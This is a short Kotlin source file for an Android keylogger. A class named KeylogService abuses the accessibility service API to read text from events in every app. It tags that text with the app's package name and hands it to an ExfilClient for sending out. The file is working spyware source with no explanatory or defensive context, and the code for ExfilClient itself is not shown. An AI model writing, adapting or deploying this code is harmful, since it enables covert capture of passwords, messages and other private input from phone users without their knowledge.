package com.lab.keylogger

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent

class KeylogService : AccessibilityService() {
    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return
        val pkg = event.packageName?.toString() ?: ""
        val text = event.text?.joinToString(" ") ?: ""
        if (text.isNotBlank()) {
            ExfilClient.send("$pkg|$text")
        }
    }
    override fun onInterrupt() {}
}
